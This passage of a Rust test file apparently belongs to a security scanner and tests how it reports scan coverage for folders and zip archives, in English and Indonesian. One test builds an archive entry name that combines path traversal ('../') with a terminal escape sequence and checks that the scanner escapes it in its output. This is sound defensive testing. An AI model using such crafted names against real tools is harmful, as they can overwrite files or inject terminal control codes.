    assert_eq!(cov.skipped.unreadable, 25);
    assert_eq!(cov.missed.len(), 20);
    let paths: Vec<&str> = cov.missed.iter().map(|m| m.path.as_str()).collect();
    let want: Vec<String> = (0..20).map(|i| format!("f{i:02}.txt")).collect();
    assert_eq!(paths, want);

    let specs: Vec<ZipSpec> = (0..25)
        .rev()
        .map(|i| encrypted_entry(&format!("f{i:02}.txt")))
        .collect();
    let zip_report = zip_from_specs(&specs);
    let (_, cov) = codebase_target(&zip_report);
    assert_eq!(cov.skipped.archive, 25);
    assert_eq!(cov.missed.len(), 20);
    let paths: Vec<&str> = cov.missed.iter().map(|m| m.path.as_str()).collect();
    assert_eq!(paths, want);
}

fn partial_report_json() -> String {
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner
        .add_large_file("big.txt", b"some text\n")
        .expect("add_large_file");
    scanner
        .add_unread_file("lost.txt")
        .expect("add_unread_file");
    scanner.finish().expect("finish")
}

#[test]
fn report_functions_keep_coverage_and_version_1_is_unknown() {
    let report_json = partial_report_json();
    let report = parse_report(&report_json);
    let (_, cov) = codebase_target(&report);
    assert_eq!(cov.state, CoverageState::Partial);

    let summary_json = summary(&report_json).expect("summary");
    let summary_value: Value = serde_json::from_str(&summary_json).expect("summary JSON");
    let failing = report
        .findings
        .iter()
        .filter(|f| f.status == Status::Fail)
        .count();
    assert_eq!(summary_value["counts"]["fail"], json!(failing));

    let md_en = markdown(&report_json, "en").expect("markdown en");
    assert!(md_en.contains("coverage: partial"), "{md_en}");
    assert!(md_en.contains("`big.txt`"), "{md_en}");
    assert!(md_en.contains("larger than 1 MiB"), "{md_en}");
    let md_id = markdown(&report_json, "id").expect("markdown id");
    assert!(md_id.contains("lebih dari 1 MiB"), "{md_id}");

    let relabeled = relabel(&report_json, "id").expect("relabel");
    let relabeled_report = parse_report(&relabeled);
    assert_eq!(codebase_target(&relabeled_report).1, cov);

    let cov_en: Value = serde_json::from_str(&coverage(&report_json, "en").expect("coverage"))
        .expect("coverage JSON");
    assert_eq!(cov_en["state"], json!("partial"));
    assert_eq!(
        cov_en["text"],
        json!("partial (1 larger than 1 MiB, 1 unreadable or not UTF-8)")
    );
    assert_eq!(
        cov_en["missed"],
        json!([
            {"path": "big.txt", "reason": "larger than 1 MiB"},
            {"path": "lost.txt", "reason": "unreadable"}
        ])
    );
    let cov_id: Value = serde_json::from_str(&coverage(&report_json, "id").expect("coverage"))
        .expect("coverage JSON");
    assert_eq!(
        cov_id["text"],
        json!("partial (1 lebih dari 1 MiB, 1 tidak bisa dibaca atau bukan UTF-8)")
    );
    assert_eq!(
        cov_id["missed"],
        json!([
            {"path": "big.txt", "reason": "lebih dari 1 MiB"},
            {"path": "lost.txt", "reason": "tidak bisa dibaca"}
        ])
    );

    let mut old: Value = serde_json::from_str(&report_json).expect("report value");
    old["version"] = json!(1);
    let old_json = old.to_string();
    let old_cov: Value =
        serde_json::from_str(&coverage(&old_json, "en").expect("coverage v1")).expect("json");
    assert_eq!(
        old_cov,
        json!({"state": "unknown", "text": "unknown", "missed": []})
    );
    let old_md = markdown(&old_json, "en").expect("markdown v1");
    assert!(old_md.contains("coverage: unknown"), "{old_md}");
    let old_relabel = relabel(&old_json, "id").expect("relabel v1");
    assert_eq!(
        codebase_target(&parse_report(&old_relabel)).1,
        Coverage::default()
    );

    let paste_report = paste("secrets", "hello\n", "en").expect("paste");
    let pasted: Value =
        serde_json::from_str(&coverage(&paste_report, "en").expect("coverage")).expect("JSON");
    assert_eq!(
        pasted,
        json!({"state": "complete", "text": "complete", "missed": []})
    );
    let pasted_id: Value =
        serde_json::from_str(&coverage(&paste_report, "id").expect("coverage")).expect("JSON");
    assert_eq!(pasted_id["text"], json!("complete"));
}

#[test]
fn coverage_wording_in_en_and_id_for_three_states_and_archive_reasons() {
    let unknown_json = {
        let mut report: Value = serde_json::from_str(&partial_report_json()).expect("report JSON");
        report["version"] = json!(1);
        report.to_string()
    };
    for lang in ["en", "id"] {
        let text = markdown(&partial_report_json(), lang).expect("markdown");
        assert!(text.contains("coverage: partial"), "{lang}: {text}");
    }
    for (lang, want) in [("en", "unknown"), ("id", "unknown")] {
        let got: Value =
            serde_json::from_str(&coverage(&unknown_json, lang).expect("coverage")).expect("JSON");
        assert_eq!(got["text"], json!(want), "{lang}");
    }

    let paste_report = paste("secrets", "hello\n", "id").expect("paste");
    let complete: Value =
        serde_json::from_str(&coverage(&paste_report, "en").expect("coverage")).expect("JSON");
    assert_eq!(complete["text"], json!("complete"));

    let report = zip_from_specs(&[
        encrypted_entry("bad.txt"),
        ZipSpec::stored("dup.txt", b"one\n"),
        ZipSpec::stored("dup.txt", b"two\n"),
    ]);
    let json_text = serde_json::to_string(&report).expect("report JSON");
    let en: Value =
        serde_json::from_str(&coverage(&json_text, "en").expect("coverage")).expect("JSON");
    assert_eq!(en["text"], json!("partial (2 unreadable in the archive)"));
    let en_missed = en["missed"].as_array().expect("missed");
    assert!(
        en_missed
            .iter()
            .any(|m| m["path"] == "bad.txt" && m["reason"] == ARCHIVE_UNREADABLE)
    );
    assert!(
        en_missed
            .iter()
            .any(|m| m["path"] == "dup.txt" && m["reason"] == ARCHIVE_DUPLICATE_NAME)
    );
    let id: Value =
        serde_json::from_str(&coverage(&json_text, "id").expect("coverage")).expect("JSON");
    assert_eq!(
        id["text"],
        json!("partial (2 tidak bisa dibaca di dalam arsip)")
    );
    let id_missed = id["missed"].as_array().expect("missed");
    assert!(
        id_missed
            .iter()
            .any(|m| m["path"] == "bad.txt" && m["reason"] == "tidak bisa dibaca di dalam arsip")
    );
    assert!(id_missed.iter().any(|m| {
        m["path"] == "dup.txt" && m["reason"] == "entri lain memiliki nama yang sama"
    }));
}

#[test]
fn to_markdown_shows_coverage_for_web_reports() {
    let report = parse_report(&partial_report_json());
    let md = to_markdown(&report, Lang::Id);
    assert!(md.contains("tidak diperiksa"), "{md}");
    assert!(md.contains("big.txt"), "{md}");
}

#[test]
fn unsafe_name_with_an_escape_sequence_is_kept_raw_and_escaped_in_markdown() {
    let name = "../\x1b[2Jescape.txt";
    let report = zip_from_specs(&[
        stored_entry("ok.txt", b"hello\n"),
        stored_entry(name, b"secret\n"),
    ]);
    assert_cover(
        &report,
        1,
        CoverageState::Partial,
        &[("archive", 1)],
        false,
        &[(name, ARCHIVE_UNREADABLE)],
    );
    let json_text = serde_json::to_string(&report).expect("report JSON");
    let en: Value =
        serde_json::from_str(&coverage(&json_text, "en").expect("coverage")).expect("JSON");
    assert_eq!(en["missed"][0]["path"], json!(name));
    let md = markdown(&json_text, "en").expect("markdown");
    assert!(md.contains("`../\\u{1B}[2Jescape.txt`"), "{md}");
    assert!(!md.contains('\x1b'), "raw ESC leaked into Markdown: {md:?}");
}

#[test]
fn zip_directory_entries_are_not_counted() {
    let dirs: Vec<fn(&str) -> ZipSpec> = vec![
        |path| ZipSpec::stored(path, b""),
        encrypted_entry,
        zip64_entry,
        unsupported_entry,
    ];
    for make in dirs {
        for dir in ["dir/", "./", "a/./"] {
            let report = zip_from_specs(&[stored_entry("ok.txt", b"hello\n"), make(dir)]);
            assert_cover(&report, 1, CoverageState::Complete, &[], false, &[]);
        }
    }
}

#[test]
fn dropped_root_level_zip_entry_leaves_top_folder_and_findings_unchanged() {
    let context = b"[context]\nrepo_visibility = \"private\"\n".to_vec();
    let base = vec![
        stored_entry("demo/zwei.toml", context.clone()),
        stored_entry("demo/src/app.js", b"console.log('hello');\n"),
        stored_entry("demo/.vscode/tasks.json", folder_open_tasks()),
    ];
    let baseline = zip_from_specs(&base);
    let (base_files, base_cov) = codebase_target(&baseline);
    assert_eq!(base_files, 3);
    assert_eq!(base_cov.state, CoverageState::Complete);
    assert_eq!(baseline.applied_context, vec![APPLIED_PRIVATE.to_string()]);
    let base_findings: Vec<(String, String, String)> = baseline
        .findings
        .iter()
        .map(|f| {
            (
                f.rule_id.clone(),
                f.location
                    .as_ref()
                    .map(|l| l.file.clone())
                    .unwrap_or_default(),
                f.fingerprint.clone(),
            )
        })
        .collect();
    assert!(!base_findings.is_empty(), "{:#?}", baseline.findings);
    assert!(
        base_findings
            .iter()
            .any(|(_, file, _)| file == ".vscode/tasks.json"),
        "{base_findings:#?}"
    );
    assert!(
        base_findings
            .iter()
            .all(|(_, file, _)| !file.starts_with("demo/"))
    );

    for (label, extra, state, counts, missed) in [
        (
            "root symlink",
            symlink_entry("link.txt"),
            CoverageState::Complete,
            vec![("symlink", 1)],
            vec![],
        ),
        (
            "root encrypted",
            encrypted_entry("secret.txt"),
            CoverageState::Partial,
            vec![("archive", 1)],
            vec![("secret.txt", ARCHIVE_UNREADABLE)],
        ),
    ] {
        let mut specs = base.clone();
        specs.push(extra);
        let report = zip_from_specs(&specs);
        let (files, cov) = codebase_target(&report);
        assert_eq!(files, base_files, "{label}");
        assert_eq!(cov.state, state, "{label}: {cov:#?}");
        assert_eq!(cov.skipped, expected_skipped(&counts), "{label}");
        let got_missed: Vec<(String, String)> = cov
            .missed
            .iter()
            .map(|m| (m.path.clone(), m.reason.clone()))
            .collect();
        let want_missed: Vec<(String, String)> = missed
            .iter()
            .map(|(p, r)| ((*p).to_string(), (*r).to_string()))
            .collect();
        assert_eq!(got_missed, want_missed, "{label}");
        assert_eq!(report.applied_context, baseline.applied_context, "{label}");
        let findings: Vec<(String, String, String)> = report
            .findings
            .iter()
            .map(|f| {
                (
                    f.rule_id.clone(),
                    f.location
                        .as_ref()
                        .map(|l| l.file.clone())
                        .unwrap_or_default(),
                    f.fingerprint.clone(),
                )
            })
            .collect();
        assert_eq!(findings, base_findings, "{label}");
    }
}

#[test]
fn unreadable_root_zwei_toml_refuses_the_folder_scan_selected_or_ignored() {
    for ignored in [false, true] {
        let ignore = if ignored { "zwei.toml\n" } else { "other\n" };
        let files = [
            (".gitignore".to_string(), ignore.as_bytes().to_vec()),
            ("ok.txt".to_string(), b"hello\n".to_vec()),
            (
                "zwei.toml".to_string(),
                b"[context]\nrepo_visibility = \"private\"\n".to_vec(),
            ),
        ];
        let listing: Vec<Value> = files
            .iter()
            .map(|(path, bytes)| json!({ "path": path, "size": bytes.len() }))
            .collect();
        let ignores = vec![json!({ "dir": "", "text": ignore })];
        let selected: Value = serde_json::from_str(
            &api::select(&json!(listing).to_string(), &json!(ignores).to_string(), "")
                .expect("select"),
        )
        .expect("select JSON");
        let selected_files: Vec<&str> = selected["files"]
            .as_array()
            .expect("files")
            .iter()
            .map(|p| p.as_str().expect("path"))
            .collect();
        assert_eq!(
            selected_files.contains(&"zwei.toml"),
            !ignored,
            "ignored={ignored}: {selected_files:?}"
        );

        let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
        scanner.add_file("ok.txt", b"hello\n").expect("add_file");
        // The browser could not read the root zwei.toml, selected or ignored.
        scanner
            .refuse_context("unreadable")
            .expect("refuse_context");
        let err = scanner
            .finish()
            .expect_err("unreadable zwei.toml is refused");
        assert_eq!(err.code(), "bad_input", "ignored={ignored}");
        assert!(
            err.to_string().contains("zwei.toml"),
            "ignored={ignored}: {err}"
        );
    }
}

#[test]
fn dropped_unlistable_folder_follows_directory_ignore_rules() {
    let listing = json!([
        { "path": ".gitignore", "size": 6 },
        { "path": "ok.txt", "size": 6 },
        { "path": "data/", "size": 0 },
    ]);
    let ignored = json!([{ "dir": "", "text": "data/\n" }]);
    let ignored_selection: Value = serde_json::from_str(
        &api::select(&listing.to_string(), &ignored.to_string(), "").expect("select"),
    )
    .expect("select JSON");
    assert_eq!(
        ignored_selection["files"],
        json!([".gitignore", "ok.txt"]),
        "a directory-only pattern ignores the dropped folder itself"
    );

    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner
        .add_file(".gitignore", b"data/\n")
        .expect("add_file");
    scanner.add_file("ok.txt", b"hello\n").expect("add_file");
    let report = parse_report(&scanner.finish().expect("finish"));
    assert_cover(&report, 2, CoverageState::Complete, &[], false, &[]);

    let not_ignored = json!([{ "dir": "", "text": "other/\n" }]);
    let reachable_selection: Value = serde_json::from_str(
        &api::select(&listing.to_string(), &not_ignored.to_string(), "").expect("select"),
    )
    .expect("select JSON");
    assert_eq!(
        reachable_selection["files"],
        json!([".gitignore", "data", "ok.txt"]),
        "a reachable unlistable folder is listed by its own path"
    );
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner
        .add_file(".gitignore", b"other/\n")
        .expect("add_file");
    scanner.add_file("ok.txt", b"hello\n").expect("add_file");
    scanner.add_unread_file("data").expect("add_unread_file");
    let report = parse_report(&scanner.finish().expect("finish"));
    assert_cover(
        &report,
        2,
        CoverageState::Partial,
        &[("unreadable", 1)],
        false,
        &[("data", UNREADABLE)],
    );
}

#[test]
fn large_unread_open_command_keeps_too_large_reason_and_counts_once() {
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner
        .add_left_out_file(".vscode/tasks.json", MIB as u64 + 1, &[])
        .expect("add_left_out_file");
    scanner
        .add_unread_file(".vscode/tasks.json")
        .expect("add_unread_file");
    let report = parse_report(&scanner.finish().expect("finish"));
    assert_cover(
        &report,
        0,
        CoverageState::Partial,
        &[("unreadable", 1)],
        false,
        &[(".vscode/tasks.json", UNREADABLE)],
    );
    let found: Vec<_> = report
        .findings
        .iter()
        .filter(|f| OPEN_COMMAND_RULE_IDS.contains(&f.rule_id.as_str()))
        .collect();
    assert_eq!(found.len(), 1, "{:#?}", report.findings);
    assert_eq!(found[0].status, Status::Skipped);
    assert!(
        found[0].evidence.iter().any(|e| e.contains("too large")),
        "{:#?}",
        found[0]
    );
    assert!(
        !found[0].evidence.iter().any(|e| e.contains("unreadable")),
        "{:#?}",
        found[0]
    );
}
